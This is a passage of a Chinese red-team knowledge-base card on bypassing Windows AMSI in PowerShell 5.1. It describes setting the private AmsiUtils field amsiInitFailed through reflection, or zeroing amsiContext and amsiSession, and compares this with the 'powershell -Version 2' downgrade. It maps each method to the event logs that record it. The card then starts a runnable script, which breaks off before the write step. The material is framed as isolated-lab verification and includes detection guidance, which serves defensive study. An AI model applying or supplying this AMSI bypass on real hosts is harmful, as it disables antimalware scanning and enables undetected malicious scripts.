# AMSI 初始化失败与反射降级（R-C2X-30）
语言/运行时：PowerShell 5.1（Windows PowerShell） ｜ 平台与架构：Windows 10/11 x64、x86（系统内置 Windows PowerShell 5.1；仅自有隔离靶场当前会话） ｜ 依赖与版本：Windows PowerShell 5.1（.NET Framework 4.x，系统自带）；对照 `-Version 2` 需 .NET Framework 3.5（含 2.0/3.0）功能 ｜ 前提与权限：自有隔离靶场会话、FullLanguage 无约束语言模式、当前用户可在自身进程内反射读写私有静态字段；不针对真实主机、他人进程或第三方安全产品 ｜ 动作：解析 `<PATCH_FIELD>` → `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` 取私有静态字段 → 置位 `amsiInitFailed` 或清空 `amsiContext`/`amsiSession` → 输出结构化状态 → 退出前恢复原值；对照 `-Version 2` 降级前提 ｜ 占位符：`<PATCH_FIELD>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应清单行 R-C2X-30，只解决一个验证问题：在自有隔离靶场的 Windows PowerShell 5.1 会话里，AMSI 初始化状态依赖 `System.Management.Automation.AmsiUtils` 的哪些私有静态字段，以及这些状态变化在 400/4104 脚本块日志、`Microsoft-Windows-PowerShell/Operational` 与 AMSI 状态事件上留下什么可观测痕迹。代码单元给出完整自包含脚本，对**当前进程自身**的 `AmsiUtils` 字段做一次读—置位—读回—恢复，并把每一步写成 JSON Lines 到 `stderr`；`-Selftest` 只检查字段是否存在，不写任何值。脚本不加载或下载外部载荷、不执行 `Invoke-Expression`、不调用 `amsi.dll` 的 P/Invoke、不修改 `amsi.dll` 代码页、不关闭脚本块日志或模块日志、不写注册表与服务、不访问网络。

边界限定如下：

- 只用于自有隔离靶场或自有测试虚拟机，验证 AMSI 初始化依赖与日志覆盖面。不提供针对真实主机或第三方安全产品的规避部署步骤，也不提供关闭 `ScriptBlockLogging`、`cachedGroupPolicySettings` 或 `ScriptBlock.signatures` 的做法；库内 [Windows - AMSI Bypass](<../../../../../参考资料/引用原文/公开文章与工具选编/PayloadsAllTheThings/Windows - AMSI Bypass.md>) 中的 `WMF5 autologging bypass`、`Disable Script Logging` 等段落只作来源登记，本卡不采用、不展开。
- 置位只在当前 PowerShell 进程内有效，脚本退出前恢复原值；新开进程不受影响。本卡不把降级状态做成持久化，也不跨进程操作。
- 配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码按 [代码卡组装公共约定](../../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../../../项目文档/数据契约.md) 的「代码卡」一节；写法与注释按 [写作规范](../../../../../../项目文档/写作规范.md)。
- 机制正文直接引用库内已有材料，不重复展开：主文档 [AMSI 架构与绕过：源码级拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 第 4.1、6.3、7 节，[拆解注释：PowerShell `AmsiUtils` 初始化与扫描路径](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/PowerShell-AmsiUtils初始化与扫描路径注释.md)，[AMSI 相关行为的检测映射](../../../../终端检测机制深挖/AMSI架构与绕过/检测映射.md)，以及 [无文件执行与脚本引擎：检测映射](../../../../内存与执行环境/无文件执行与脚本引擎/检测映射.md)。上述源码注释以 PowerShell 7.x 提交 `6460b241f9291c850a0df92000b3544191739748` 为准，5.1 的字段差异在本卡内单列，未逐行源码核验的部分标为未核实。

### 与 `-Version 2` 降级的对照

`powershell.exe -Version 2` 走的是 PowerShell 2.0 引擎（CLR 2.0），该引擎早于 Windows 10 / Server 2016 引入的 AMSI，因此不调用 `AmsiUtils` 与 `AmsiScanBuffer`。把它与反射置位对照，需要同时满足与区分以下条件：

| 对照项 | 反射置位 `amsiInitFailed` | `powershell.exe -Version 2` 降级 |
| --- | --- | --- |
| 引擎与运行时 | Windows PowerShell 5.1，.NET Framework 4.x | PowerShell 2.0 引擎，依赖 .NET Framework 2.0/3.5 功能（Windows 10/11 上需在「启用或关闭 Windows 功能」启用 .NET Framework 3.5，它包含 2.0/3.0） |
| 前提条件 | FullLanguage 无约束语言模式；当前会话可执行反射 | 已安装并启用 .NET Framework 3.5 且本机存在 2.0 引擎；未安装时 2.0 引擎无法启动，可能报错或退回 5.1，必须用 `$PSVersionTable.PSVersion` 核实实际版本，不能只看命令行 |
| 作用范围 | 仅当前进程当前会话，退出前可恢复 | 新启动的 2.0 引擎进程；每个新进程都需带 `-Version 2` 参数 |
| 脚本块日志 | 反射置位不关闭 4104；日志仍由 5.1 引擎产生，可在 4104 中看到反射相关脚本文本 | 2.0 引擎本身没有 PowerShell 5.0 引入的脚本块日志功能，但**不能据此把 `-Version 2` 当作绕过脚本块日志的手段**：进程命令行参数 `-Version 2` 由 Security 4688（开启命令行审核）与 Sysmon 1 `CommandLine` 记录；若宿主策略、转录或外部遥测在 5.1 启动器与主机层生效，它们不因 2.0 引擎而消失；本卡不提供任何关闭或篡改日志配置的步骤 |
| 主要观测 | 4104 中的 `AmsiUtils`/`NonPublic,Static`/`SetValue` 文本；AMSI 状态 ETW 的 `ScanContent-InitFail`（Analytic 通道需显式开启） | 进程命令行含 `-Version 2`、Security 4688/Sysmon 1 的 `CommandLine`、`Microsoft-Windows-PowerShell/Operational` 400 的引擎版本线索（事件号与字段以目标版本 manifest 为准，写卡时回填） |

### PowerShell 7+ 不适用原因

本卡的字段名、绑定标志与行为均绑定 Windows PowerShell 5.1，PowerShell 6/7（`pwsh.exe`，PSEdition 为 `Core`）不适用，原因有三：

1. **字段名不同**：库内归档的 7.x 源码 `SecuritySupport.cs` 使用 `s_amsiInitFailed`、`s_amsiContext`、`s_amsiSession`（见 [拆解注释](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/PowerShell-AmsiUtils初始化与扫描路径注释.md) 第 6 节），而 5.1 上公开记录的字段名是 `amsiInitFailed`、`amsiContext`、`amsiSession`。用 5.1 的名字去 7.x 找字段会得到 `$null`。
2. **运行时写入约束不同**：7.x 的 `s_amsiInitFailed` 声明为 `private static readonly bool`（`SecuritySupport.cs:1612`），.NET Core/5+ 对 `initonly` 静态字段的反射 `SetValue` 限制比 .NET Framework 4.x 严格；5.1 上该字段是否为 `readonly`、能否经 `SetValue` 写入，须在目标 5.1 构建上核对，本卡未实测。
3. **初始化与平台分支不同**：7.x 的 P/Invoke 声明带 `[DefaultDllImportSearchPaths(DllImportSearchPath.System32)]`；非 Windows 构建（`#if UNIX`）的 `ScanContent`/`ReportContent` 直接返回“未检出”，不存在 `AmsiUtils` 可置位的 AMSI 初始化链。因此脚本在版本预检阶段遇到 PSEdition `Core` 或非 5.1 版本时以退出码 3（`E_VERSION`）拒绝，不执行任何反射写操作。

## 调用链关键约定与易错点

1. **类型入口 `[Ref].Assembly.GetType(...)` 的含义**。`[Ref]` 是 `System.Management.Automation.PSReference` 的类型 Accelerator，其 `Assembly` 指向 `System.Management.Automation.dll`，即承载 `System.Management.Automation.AmsiUtils` 的程序集。写成 `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` 比 `[System.Management.Automation.AmsiUtils]` 更常用于探测：类型不可见时 `GetType` 返回 `$null` 而不是抛异常，便于分支判读；直接写类型名会在解析期失败或受可见性限制。该调用只取得 `Type` 对象，不触发静态构造；首次 `GetValue`/`SetValue` 才会触发 `AmsiUtils` 静态构造与真实的 `AmsiInitialize`/`AmsiOpenSession` 初始化。

2. **私有静态字段与 `BindingFlags` 的精确匹配**。`AmsiUtils` 的这些字段是 `private static`，`Type.GetField(string)` 的默认绑定标志只查 `Public | Instance | Static`，会直接返回 `$null`。必须显式给 `[System.Reflection.BindingFlags]::NonPublic -bor [System.Reflection.BindingFlags]::Static`（数值 `0x20 -bor 0x08 = 0x28`，字符串形式 `'NonPublic,Static'`）。`FlattenHierarchy` 对本类型自身声明的静态字段不是必需；若未来某构建把字段移到基类，才需要追加 `FlattenHierarchy`。`GetField` 找不到字段时**不抛异常**，必须显式判断 `$null`，否则后续 `.SetValue(...)` 会报 `You cannot call a method on a null-valued expression`，掩盖真实原因。

3. **不同 5.1 构建的字段名与类型差异**。公开资料（库内 [Windows - AMSI Bypass](<../../../../../参考资料/引用原文/公开文章与工具选编/PayloadsAllTheThings/Windows - AMSI Bypass.md>) 的 `Using Matt Graebers Reflection method`、`Forcing an error` 段落）记录 5.1 上的 `amsiInitFailed`（`bool`）、`amsiContext`（`IntPtr`）、`amsiSession`（`IntPtr`）；而 7.x 归档源码使用 `s_` 前缀。不同 Windows 10/11 与 WMF 补丁级别下，`AmsiUtils` 的私有字段名、是否 `readonly`、字段类型都可能有出入，本卡不假定某一构建必然存在某字段。脚本因此把 `<PATCH_FIELD>` 做成可配置值，并在置位前核对 `FieldType` 与预期类型相符（`*InitFailed` 为 `[bool]`，`*Context`/`*Session` 为 `[IntPtr]`），不匹配按退出码 3（`E_VERIFY`）拒绝。库内 [来源说明：AMSI架构与绕过](../../../../../参考资料/来源说明/红队与对抗/AMSI架构与绕过.md) 第 5 节也明确记录「PowerShell 5.1 与 7.x 的 AMSI 实现差异未逐行比对」，5.1 各构建的字段名清单属**未核实项**。

4. **置位 `amsiInitFailed` 为什么等于降级**。按 7.x 源码语义（[机制与源码拆解](../../../../终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 第 4.1 节与 [AmsiUtils 注释](../../../../终端检测机制深挖/AMSI架构与绕过/拆解注释/PowerShell-AmsiUtils初始化与扫描路径注释.md) 第 1、3 节）：`AmsiUtils` 静态构造执行 `s_amsiInitFailed = !CheckAmsiInit()`；`CheckAmsiInit` 在上下文或会话为零时调用 `AmsiInitialize`/`AmsiOpenSession`，任一失败即返回 `false` 并把失败位置为 `true`。此后 `ScanContent`/`WinScanContent` 在入口检查初始化失败标志，直接写一条 `ScanContent-InitFail` 状态事件并返回 `AMSI_RESULT_NOT_DETECTED`（值为 1），不再调用 `AmsiScanBuffer`。这就是「失败即放行」的容错取舍：PowerShell 不因安全产品不可用而拒绝脚本，而是把扫描失败当成未检出。把 `amsiInitFailed` 置为 `$true` 正是把这个已存在的降级分支提前触发，使 `Init`/`CheckAmsiInit` 在后续调用中被短路或进入降级路径，不需要改写 `amsi.dll` 的代码页。**注意**：`init-True` 状态事件由静态构造发出，若初始化成功后才反射置位，遥测上预期出现的是后续扫描的 `ScanContent-InitFail` 而不是新的 `init-True`；5.1 的精确状态字符串与事件号未在库内 5.1 源码核验，写卡时回填。

5. **`amsiContext` / `amsiSession` 的置位语义与风险**。这两个字段是 `IntPtr` 上下文与会话句柄。`CheckAmsiInit` 在 `s_amsiContext == IntPtr.Zero` 时重新调用 `AmsiInitialize`，在会话句柄为零时重新 `AmsiOpenSession`；因此把它们**清空为零**不是稳定禁用，而是让下一次扫描重新初始化（若初始化同时失败才会落到 `InitFail`）。把 `amsiContext` 改成任意伪造的非零整数，会让 `AmsiScanBuffer` 收到无效 `HAMSICONTEXT` 并交由原生 `amsi.dll` 与提供程序解引用，可能触发访问冲突或进程崩溃；本卡刻意不实现伪造非零指针，只支持清空为零并恢复原值的状态探测。默认 `<PATCH_FIELD>` 取 `amsiInitFailed`。

6. **ConstrainedLanguage 模式与 `SetValue` 被拦截的条件**。脚本先读 `$ExecutionContext.SessionState.LanguageMode`：只有 `FullLanguage` 允许继续。处于 `ConstrainedLanguage`（由 WDAC/AppLocker/设备保护或会话策略触发）时，PowerShell 的语言模式策略限制任意 .NET 类型与成员访问，`[Ref].Assembly.GetType(...)`、`GetField(...)` 或 `SetValue(...)` 会被运行时拦截并抛出 `MethodInvocationException`/`VerificationException`；`RestrictedLanguage`、`NoLanguage` 同样不允许。脚本在该预检处直接以退出码 4（`E_PERM`）停止，不做任何反射。即使预检通过，目标 5.1 构建或安全产品也可能对 `FieldInfo.SetValue` 施加限制（例如字段为 `readonly` 导致 `FieldAccessException`），这类异常同样归入 4（`E_PERM`）。语言模式预检是安全边界守卫，不是绕过 CLM 的手段。

7. **字段缺失或 `BindingFlags` 不匹配的失败判读**。按以下顺序定位：
   - `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')` 返回 `$null`：当前运行时不是带 `AmsiUtils` 的 Windows PowerShell 5.1，或程序集/类型名被改动；退出码 1（`E_NOT_FOUND`）。
   - `GetType` 成功但 `GetField($FieldName, NonPublic|Static)` 返回 `$null`：常见原因有三，`<PATCH_FIELD>` 拼错、字段属于 7.x 的 `s_` 命名、或 `BindingFlags` 漏了 `NonPublic`/`Static`。脚本日志会同时记录类型名、字段名与标志数值 `0x28`，便于区分；退出码 1（`E_NOT_FOUND`）。`-Selftest` 可用于只读排查这一层，不写值。
   - 字段存在但 `FieldType` 与预期 `[bool]`/`[IntPtr]` 不符：说明该构建字段语义变化，退出码 3（`E_VERIFY`），不写值。
   - `SetValue` 抛异常：按异常类型分为权限/只读受限（4，`E_PERM`）与意外运行时失败（2，`E_INTERNAL`）；无论哪一类，`finally` 都会尝试恢复原值。

## 配置占位符与日志

本卡只使用三个占位符，其中 `<PATCH_FIELD>` 为本卡扩展占位符（R-C2X-D02 第 2 节固定表尚未登记，合并时由维护者补登并同步 D18 术语表）；`<CONFIG_FILE>`、`<LOG_LEVEL>` 已登记在 D02 第 2.4 节。四层注入优先级按 D02 第 3.2 节：`命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 脚本内置默认值`（PowerShell 脚本无编译期默认宏，第四层由脚本常量承担）。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 命令行参数（PowerShell 命名参数，兼容 `-`/`--` 前缀） | 用途与约束 |
| --- | --- | --- | --- | --- | --- |
| `<PATCH_FIELD>` | enum，默认 `amsiInitFailed` | `patch_field` | `CSKF_PATCH_FIELD` | `-PatchField` / `--patch-field` | 目标字段名；仅接受下表白名单；7.x 名称只识别不置位 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `-Config` / `--config` | 可选 JSON 配置，≤1 MiB，UTF-8 无 BOM，顶层须为对象；显式指定但不存在退出 1 |
| `<LOG_LEVEL>` | enum，默认 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | `-LogLevel` / `--log-level` | `DEBUG`/`INFO`/`WARN`/`ERROR`，低于该级别不写 |

`<PATCH_FIELD>` 适用版本说明：

| 取值 | 字段类型 | 适用版本 | 置位动作 | 说明 |
| --- | --- | --- | --- | --- |
| `amsiInitFailed`（默认） | `[bool]` | Windows PowerShell 5.1 | 置为 `$true` | 主路径：触发 `ScanContent` 的 `InitFail` 短路；退出前恢复原布尔值 |
| `amsiContext` | `[IntPtr]` | Windows PowerShell 5.1 | 置为 `[IntPtr]::Zero` | 状态探测：清空上下文会使下次检查重走 `AmsiInitialize`；不构造伪造非零指针 |
| `amsiSession` | `[IntPtr]` | Windows PowerShell 5.1 | 置为 `[IntPtr]::Zero` | 状态探测：清空会话会使下次检查重开 `AmsiOpenSession` |
| `s_amsiInitFailed`、`s_amsiContext`、`s_amsiSession` | `[bool]` / `[IntPtr]` | PowerShell 7.x（库内归档 7.x 源码） | 拒绝置位 | 仅用于识别与版本提示；命中即以退出码 3（`E_VERSION`）拒绝，不调用 `GetValue`/`SetValue` |

PowerShell 5.1 的 `ConvertFrom-Json` 不拒绝重复键（D02 第 3.2 节要求拒绝），配置文件须由操作者手工保证无重复键；脚本对 JSON 显式执行大小上限、UTF-8 BOM、严格 UTF-8 解码、语法与顶层对象类型检查，未知字段只记一次 `WARN` 计数，不打印字段名与字段值。

日志采用 D02 第 4 节 JSON Lines，输出到 `stderr`（不写文件，避免额外落盘），UTF-8 无 BOM，每行一个完整对象，`component` 固定 `amsirefl`，`session_id`/`task_id` 固定空串；可选 `err` 为 `E_*` 短码加简短原因，`duration_ms` 为本次操作耗时。状态字段只记录 `zero`/`nonzero` 或布尔值，不输出指针数值与内存地址。一条虚构的成功状态行（时间戳与耗时为示意，不是实测输出；单行，可用 `jq -c .` 校验）：`{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"amsirefl","event":"state.set","session_id":"","task_id":"","rc":0,"msg":"field set: AmsiUtils.amsiInitFailed False->True flags=0x28 mode=FullLanguage","duration_ms":2}`

| 退出码 | 短码 | 触发场景（脚本实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `-Help`；`-Selftest` 通过；置位并读回一致且恢复成功；字段已处于目标状态（未写入，直接退出 0） |
| 1 | `E_ARG` | 未知参数、位置参数、选项缺值或重复、`--patch-field` 为空或含非法字符、`<LOG_LEVEL>` 非枚举、显式 `<CONFIG_FILE>` 不存在或为空路径 |
| 1 | `E_NOT_FOUND` | `AmsiUtils` 类型不存在，或 `GetField(..., NonPublic\|Static)` 返回 `$null`（字段名错误、7.x `s_` 命名或 `BindingFlags` 不匹配） |
| 2 | `E_INTERNAL` | `GetValue`/`SetValue` 发生非权限类意外异常；读回值与目标值不一致；退出前恢复失败（此时当前进程状态可能未还原，需结束该靶场进程） |
| 3 | `E_JSON` | JSON 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误或顶层不是对象 |
| 3 | `E_VERSION` | 非 Windows PowerShell 5.1（含 PSEdition `Core` 的 PowerShell 7+），或 `<PATCH_FIELD>` 属于 7.x 的 `s_` 命名 |
| 3 | `E_VERIFY` | JSON 字段类型不符；`FieldType` 与预期 `[bool]`/`[IntPtr]` 不符；字段读回值类型异常 |
| 4 | `E_PERM` | `LanguageMode` 非 `FullLanguage`（ConstrainedLanguage/RestrictedLanguage/NoLanguage）；`SetValue` 被 CLM 或 `FieldAccessException`/`VerificationException` 拦截；配置文件读取被拒 |

## 代码单元：完整可复制运行的 PowerShell 5.1 脚本

下面的自包含脚本保存为 `AMSI反射降级.ps1`（UTF-8 无 BOM），只依赖 Windows PowerShell 5.1 内置类型，逐段注释了四层配置合并、`BindingFlags` 选择、字段含义、置位前检查、`-Selftest` 只读模式、状态读回与退出前恢复。

```powershell
# AMSI反射降级.ps1
# R-C2X-30：Windows PowerShell 5.1 中 AmsiUtils 私有静态字段的只读自检与置位/恢复验证。
# 输入：命令行 -PatchField/-Config/-LogLevel/-Selftest/-Help（兼容 -- 前缀），
#       环境变量 CSKF_PATCH_FIELD/CSKF_CONFIG/CSKF_LOG_LEVEL，可选 JSON 配置。
# 输出：JSON Lines 到 stderr（D02 第 4 节字段），退出码 0–4（D02 第 5 节）。
# 安全边界：仅操作当前进程自身；退出前恢复原值；不写注册表/文件/网络，
#           不执行任何载荷、不关闭脚本块日志、不绕过 ConstrainedLanguage。

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# 携带 D02 退出码与短码的自定义异常，便于在 finally 完成恢复后再统一退出。
class CskfFailure : System.Exception {
    [int]$Code
    [string]$Short
    CskfFailure([int]$code, [string]$short, [string]$message) : base($message) {
        $this.Code = $code
        $this.Short = $short
    }
}

# ---------------- 常量与字段白名单 ----------------
# 常量即 D02 第四层（脚本内置默认）；PowerShell 脚本没有编译期默认宏。
$Component = 'amsirefl'
$TypeFullName = 'System.Management.Automation.AmsiUtils'
$DefaultConfig = './cskf.json'
$DefaultLogLevel = 'INFO'
$DefaultPatchField = 'amsiInitFailed'
$MaxConfigBytes = 1048576
$AllowedLogLevels = @('DEBUG', 'INFO', 'WARN', 'ERROR')

# 字段名 -> 适用运行时版本。7.x 的 s_ 前缀字段名只允许识别，不允许置位。
$KnownFields = @{
    'amsiInitFailed'    = '5.1'
    'amsiContext'       = '5.1'
    'amsiSession'       = '5.1'
    's_amsiInitFailed'  = '7.x'
    's_amsiContext'     = '7.x'
    's_amsiSession'     = '7.x'
}

# 各字段的预期 CLR 类型；置位前用 FieldInfo.FieldType 核对，防止语义变化导致误写。
$ExpectedFieldTypes = @{
    'amsiInitFailed'    = [bool]
    'amsiContext'       = [IntPtr]
    'amsiSession'       = [IntPtr]
    's_amsiInitFailed'  = [bool]
    's_amsiContext'     = [IntPtr]
    's_amsiSession'     = [IntPtr]
}

# BindingFlags 必须包含 NonPublic：AmsiUtils 的字段为 private static。
# 只传字段名时 GetField 默认查 Public|Instance|Static，必然返回 $null。
# 数值 0x20 (NonPublic) -bor 0x08 (Static) = 0x28。
$BindFlags = [System.Reflection.BindingFlags]::NonPublic -bor [System.Reflection.BindingFlags]::Static

function Stop-Cskf([int]$Code, [string]$Short, [string]$Message) {
    throw [CskfFailure]::new($Code, $Short, $Message)
}

# 日志级别数字，用于按 <LOG_LEVEL> 过滤；配置解析前按 INFO(1) 过滤。
function Get-LevelNumber([string]$Level) {
    switch ($Level) {
        'DEBUG' { return 0 }
        'INFO'  { return 1 }
        'WARN'  { return 2 }
        'ERROR' { return 3 }
        default { return 1 }
    }
}
$CurrentLevelNumber = 1

# ---------------- D02 JSON Lines 日志 ----------------
function Write-CskfLog {
    param(
        [string]$Level,
        [string]$Event,
        [int]$Rc,
        [string]$Msg,
        [string]$Err = '',
        [int]$DurationMs = -1
    )
    if ((Get-LevelNumber $Level) -lt $CurrentLevelNumber) { return }

    # ts 必须为 RFC 3339 UTC 毫秒且带 Z，使用固定区域设置避免本地格式差异。
    $Ts = [DateTime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ss.fffZ', [Globalization.CultureInfo]::InvariantCulture)
    $Record = [ordered]@{
        ts         = $Ts
        level      = $Level
        component  = $Component
        event      = $Event
        session_id = ''
        task_id    = ''
        rc         = $Rc
        msg        = $Msg
    }
    if ($Err -ne '') { $Record['err'] = $Err }
    if ($DurationMs -ge 0) { $Record['duration_ms'] = $DurationMs }

    # ConvertTo-Json -Compress 在 5.1 上输出单行；[ordered] 保持 D02 字段顺序。
    $Line = ConvertTo-Json -InputObject $Record -Compress -Depth 4
    [Console]::Error.WriteLine($Line)
}

# 把字段值转成不含内存地址的可迁移描述：布尔值与 zero/nonzero。
# 不打印指针数值，避免泄露 ASLR 信息，也便于不同环境对比日志。
function Format-FieldValue([object]$Value, [Type]$FieldType) {
    if ($FieldType -eq [bool]) { return ([bool]$Value).ToString() }
    if ($FieldType -eq [IntPtr]) {
        if ($null -eq $Value -or ([IntPtr]$Value) -eq [IntPtr]::Zero) { return 'zero' }
        return 'nonzero'
    }
    return 'other'
}

# ---------------- 命令行解析（手动解析以兼容 -X 与 --X 两种写法） ----------------
function Parse-CliArgs([string[]]$Argv) {
    $Opts = [ordered]@{
        Config     = $null
        LogLevel   = $null
        PatchField = $null
        Selftest   = $false
        Help       = $false
    }
    for ($i = 0; $i -lt $Argv.Count; $i++) {
        $Token = [string]$Argv[$i]
        if (-not $Token.StartsWith('-') -or $Token -eq '-') {
            Stop-Cskf 1 'E_ARG' 'unexpected positional argument'
        }
        $Name = $Token
        $Inline = $null
        $Eq = $Token.IndexOf('=')
        if ($Eq -ge 0) {
            $Name = $Token.Substring(0, $Eq)
            $Inline = $Token.Substring($Eq + 1)
        }
        # 去掉前缀的 -/-- 以及内部连字符，使 -PatchField、--patch-field 等价。
        $Key = $Name.TrimStart('-').Replace('-', '').ToLowerInvariant()
        switch ($Key) {
            'help' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'help takes no value' }
                $Opts.Help = $true
            }
            'h' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'help takes no value' }
                $Opts.Help = $true
            }
            'selftest' {
                if ($null -ne $Inline) { Stop-Cskf 1 'E_ARG' 'selftest takes no value' }
                $Opts.Selftest = $true
            }
            { $_ -in @('config', 'loglevel', 'patchfield') } {
                $Value = $Inline
                if ($null -eq $Value) {
                    if ($i + 1 -ge $Argv.Count) { Stop-Cskf 1 'E_ARG' "missing value for $Name" }
                    $Value = [string]$Argv[++$i]
                }
                if ($Value -eq '') { Stop-Cskf 1 'E_ARG' "empty value for $Name" }
                switch ($Key) {
                    'config'     { $Opts.Config = $Value }
                    'loglevel'   { $Opts.LogLevel = $Value }
                    'patchfield' { $Opts.PatchField = $Value }
                }
            }
            default { Stop-Cskf 1 'E_ARG' "unknown option: $Name" }
        }
    }
    return $Opts
}

# ---------------- JSON 配置读取（D02 四层优先级中的第三层） ----------------
function Load-JsonConfig([string]$Path, [bool]$Explicit) {
    if (-not (Test-Path -LiteralPath $Path -PathType Leaf)) {
        if ($Explicit) { Stop-Cskf 1 'E_ARG' 'explicit config file not found' }
        return [PSCustomObject]@{ Present = $false; Unknown = 0; LogLevel = $null; PatchField = $null }
    }
    $FullPath = (Resolve-Path -LiteralPath $Path).ProviderPath
    try {
        $Bytes = [System.IO.File]::ReadAllBytes($FullPath)
    } catch [System.UnauthorizedAccessException] {
        Stop-Cskf 4 'E_PERM' 'config file access denied'
    } catch {
        Stop-Cskf 3 'E_JSON' 'config file read failed'
    }
    if ($Bytes.Length -eq 0) { Stop-Cskf 3 'E_JSON' 'empty config file' }
    if ($Bytes.Length -gt $MaxConfigBytes) { Stop-Cskf 3 'E_JSON' 'config file exceeds 1 MiB' }
    # D02 要求 JSON UTF-8 无 BOM。
    if ($Bytes.Length -ge 3 -and $Bytes[0] -eq 0xEF -and $Bytes[1] -eq 0xBB -and $Bytes[2] -eq 0xBF) {
        Stop-Cskf 3 'E_JSON' 'UTF-8 BOM not allowed'
    }
    $StrictUtf8 = [System.Text.UTF8Encoding]::new($false, $true)
    try {
        $Text = $StrictUtf8.GetString($Bytes)
    } catch [System.Text.DecoderFallbackException] {
        Stop-Cskf 3 'E_JSON' 'config file is not valid UTF-8'
    }
    try {
        $Obj = ConvertFrom-Json -InputObject $Text -ErrorAction Stop
    } catch {
        Stop-Cskf 3 'E_JSON' 'config file is not valid JSON'
    }
    # ConvertFrom-Json 对 [] 返回数组，对基本类型返回标量，均非顶层对象。
    if (-not ($Obj -is [System.Management.Automation.PSCustomObject])) {
        Stop-Cskf 3 'E_JSON' 'top-level JSON value is not an object'
    }
    $KnownKeys = @('log_level', 'patch_field')
    $Props = @($Obj.PSObject.Properties)
    $Unknown = 0
    foreach ($P in $Props) {
        if ($P.Name -notin $KnownKeys) { $Unknown++ }  # 未知字段只计数，不打印名称与值
    }
    $LogLevelVal = $null
    $PatchFieldVal = $null
    foreach ($P in $Props) {
        if ($P.Name -eq 'log_level') {
            if (-not ($P.Value -is [string])) { Stop-Cskf 3 'E_VERIFY' 'log_level must be a string' }
            $LogLevelVal = $P.Value
        } elseif ($P.Name -eq 'patch_field') {
            if (-not ($P.Value -is [string])) { Stop-Cskf 3 'E_VERIFY' 'patch_field must be a string' }
            $PatchFieldVal = $P.Value
        }
    }
    return [PSCustomObject]@{
        Present    = $true
        Unknown    = $Unknown
        LogLevel   = $LogLevelVal
        PatchField = $PatchFieldVal
    }
}

# 按 D02 优先级合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 脚本内置默认值。
function Resolve-ConfigValue([string]$Cli, [string]$EnvName, [string]$JsonVal, [string]$Default) {
    if ($null -ne $Cli -and $Cli -ne '') { return [PSCustomObject]@{ Value = $Cli; Source = 'cli' } }
    $EnvVal = [Environment]::GetEnvironmentVariable($EnvName)
    if ($null -ne $EnvVal -and $EnvVal -ne '') { return [PSCustomObject]@{ Value = $EnvVal; Source = 'env' } }
    if ($null -ne $JsonVal -and $JsonVal -ne '') { return [PSCustomObject]@{ Value = $JsonVal; Source = 'json' } }
    return [PSCustomObject]@{ Value = $Default; Source = 'default' }
}

function Show-Usage {
    [Console]::Out.WriteLine('AMSI反射降级.ps1 (R-C2X-30) - 仅限自有隔离靶场当前会话')
    [Console]::Out.WriteLine('用法:')
    [Console]::Out.WriteLine('  -PatchField <FIELD>  目标字段名，默认 amsiInitFailed（兼容 --patch-field）')
    [Console]::Out.WriteLine('  -Config <FILE>       JSON 配置文件，默认 ./cskf.json（兼容 --config）')
    [Console]::Out.WriteLine('  -LogLevel <LEVEL>    DEBUG|INFO|WARN|ERROR，默认 INFO（兼容 --log-level）')
    [Console]::Out.WriteLine('  -Selftest            只读模式：只检查字段是否存在，不修改任何值')
    [Console]::Out.WriteLine('  -Help                显示本帮助并退出 0')
    [Console]::Out.WriteLine('环境变量: CSKF_PATCH_FIELD, CSKF_CONFIG, CSKF_LOG_LEVEL')
    [Console]::Out.WriteLine('优先级: 命令行 > CSKF_* > JSON 字段 > 脚本内置默认值')
    [Console]::Out.WriteLine('退出码: 0 成功 | 1 参数/未找到 | 2 内部错误 | 3 校验失败 | 4 权限不足')
}

# ---------------- 主流程 ----------------
$FinalCode = 0
$FinalShort = 'E_OK'
$FieldInfo = $null
$OriginalValue = $null
$HasOriginal = $false
$Modified = $false
$FieldName = ''
$FieldVersion = ''
$Sw = [System.Diagnostics.Stopwatch]::StartNew()

try {
    $Cli = Parse-CliArgs $args
    if ($Cli.Help) {
        Show-Usage
        Write-CskfLog 'INFO' 'help' 0 'usage printed'
        exit 0
    }

    # 第三层配置：配置文件入口本身也按命令行 > 环境变量 > 默认值解析。
    $ConfigRes = Resolve-ConfigValue $Cli.Config 'CSKF_CONFIG' $null $DefaultConfig
    $ExplicitConfig = ($ConfigRes.Source -eq 'cli')
    $Cfg = Load-JsonConfig $ConfigRes.Value $ExplicitConfig
    if ($Cfg.Unknown -gt 0) {
        Write-CskfLog 'WARN' 'config.unknown' 0 ('config: ' + $Cfg.Unknown + ' unknown field(s) ignored')
    }

    $PatchRes = Resolve-ConfigValue $Cli.PatchField 'CSKF_PATCH_FIELD' $Cfg.PatchField $DefaultPatchField
    $LevelRes = Resolve-ConfigValue $Cli.LogLevel 'CSKF_LOG_LEVEL' $Cfg.LogLevel $DefaultLogLevel
    $FieldName = $PatchRes.Value
    $LogLevel = $LevelRes.Value

    # 参数校验：<PATCH_FIELD> 只接受标识符字符且在白名单内；<LOG_LEVEL> 只接受枚举。
    if ($FieldName -notmatch '^[A-Za-z_][A-Za-z0-9_]*$') {
        Stop-Cskf 1 'E_ARG' 'invalid patch_field identifier'
    }
